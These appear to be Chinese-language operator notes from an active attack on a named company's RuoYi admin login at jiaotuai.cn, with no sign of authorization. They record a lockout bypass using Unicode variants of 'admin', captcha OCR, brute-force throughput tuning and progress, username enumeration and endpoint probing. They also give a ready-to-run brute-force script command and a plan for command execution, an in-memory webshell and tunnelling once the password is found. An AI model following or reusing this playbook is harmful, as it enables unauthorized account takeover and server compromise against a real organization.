## 一、绕锁原语实测（仍然有效）
目标 https://api.jiaotuai.cn/login（同一若依实例 monitor-admin.jiaotuai.cn 计数共享）
- ádmín -> 密码输入错误1次
- a\u0301\u0301dmin -> 密码输入错误1次（多组合符叠加仍归一化到 admin）
- admİn -> 1次；admiñ -> 1次；ádmíñ -> 1次；aďḿíň -> 1次
结论：a/d/m/i/n 的重音、组合附加符、大小写变体均命中同一 admin 且各自拥有独立 5 次配额；每换一个变体即重置配额。

## 二、验证码机制（限制吞吐的关键）
- GET /captchaImage 返回 uuid+base64 算术题，ddddocr 识别（如 9*8= -> 72）。
- uuid 单次有效：同一 uuid+正确答案第二次提交返回“验证码已失效”。
- 不带 code/uuid 提交同样返回“验证码已失效”，无法关闭验证码。
- 因此每次口令尝试必须「1 次 captchaImage + 1 次 OCR + 1 次 /login」。

## 三、并发与吞吐实测（6 核客户端）
- 16 workers：96 次 / 23.2s ≈ 4.1 次/s
- 20 workers：约 4.5 次/s
- 12 workers + OMP_NUM_THREADS=1：3.2 次/s
- 32 workers + OMP_NUM_THREADS=1：120 次 / 27.5s ≈ 4.4 次/s
结论：服务端排队上限约 4.5-5.5 次/s，加并发无收益；24 workers 足够。

## 四、口令验证进度（未命中）
1) curated.txt 652 条（若依默认 admin123/admin1234/admin@123456、ruoyi123、公司/域名衍生 jiaotuai/fengchao/枫潮 + 年份/符号、中文高频、人名拼音+数字）：全部“密码输入错误1次”，无 200。
2) /tmp/jt/targeted.txt 7348 条：已跑 1392 条无命中，重启后继续，截至 2026-11-14 23:04 又跑 849 条（进度 849/5956），SUCCESS 文件不存在。
3) 累计验证口令 >2800 条，admin 正确口令仍未命中，未取得 token。

## 五、负面对照结果（省后续重试）
- 短信登录 /smsLogin：全角数字“１５８８８８８８８８８”、尾部零宽字符、末位全角数字均命中同一手机号 15888888888，但都返回“短信验证码输入错误5次，帐户锁定10分钟”，锁定计数共享，不存在手机号变体分裂；"+86"前缀与首尾空格则不匹配（账号不存在）。4 位短信码不可爆破。
- 未授权接口：GET /system/config/configKey/*、/system/config/list、/monitor/cache/getKeys/*、/monitor/logininfor/unlock/admin、/monitor/online/list、POST /api/v1/upload/token、/system/oss/upload、/api/v1/temp/uploadImage 全部 {"code":401,"msg":"认证失败，无法访问系统资源"}。
- 矩阵参数 ; 绕过：api 上 /system/*、/monitor/* 仍 401；bate 上返回 500 Internal Server Error（path 回显带分号，控制器已执行但无数据）。
- 用户名枚举：新增 jiaotuai/fengchao/jtai/whfc/administrator/root/system/manager/operator/support/kefu/dev/ops/tech/keji/superadmin/audit/finance 等 33 个候选，除 admin 外全部“账号不存在”（service/jiaotuaiai/admindev 因验证码错误未判定，可重测）。
- /.git/config、/.env、application.yml、/actuator/{env,heapdump,mappings} 在 api/monitor 均为 403/404；bate 的 /v3/api-docs 仍 200（523KB）。

## 六、可直接复用的脚本
/tmp/jt3/unibrute.py <outdir> <pwfile> <workers> [limit]
- 每个候选口令分配一个随机 Unicode 变体（a/d/m/i/n 重音集 + 0-2 个组合符），变体内最多 5 次；遇“验证码错误”换码重试同一变体，遇“锁定/不存在”换变体重试同一口令。
- 命中条件 code==200 且 data 非空，写 <outdir>/SUCCESS 并停止。
- 续跑：用 run3/w*.jsonl 里已出现的 pw 从原字典中剔除后重跑。
命令示例：
cd /tmp/jt3 && nohup env OMP_NUM_THREADS=1 python3 unibrute.py /tmp/jt3/run4 /tmp/jt3/targeted_rest.txt 24 > run4/driver.log 2>&1 &

## 七、下一步（拿到 token 后的落点）
若命中 admin 口令：POST /login 得 data.token -> 带 Authorization: Bearer <token> 调 /system/user/list 验证超管权限 -> 走 /monitor/job 定时任务 invokeTarget 或 /tool/gen 建表 SQL 做命令执行/落内存马，再登记会话与隧道。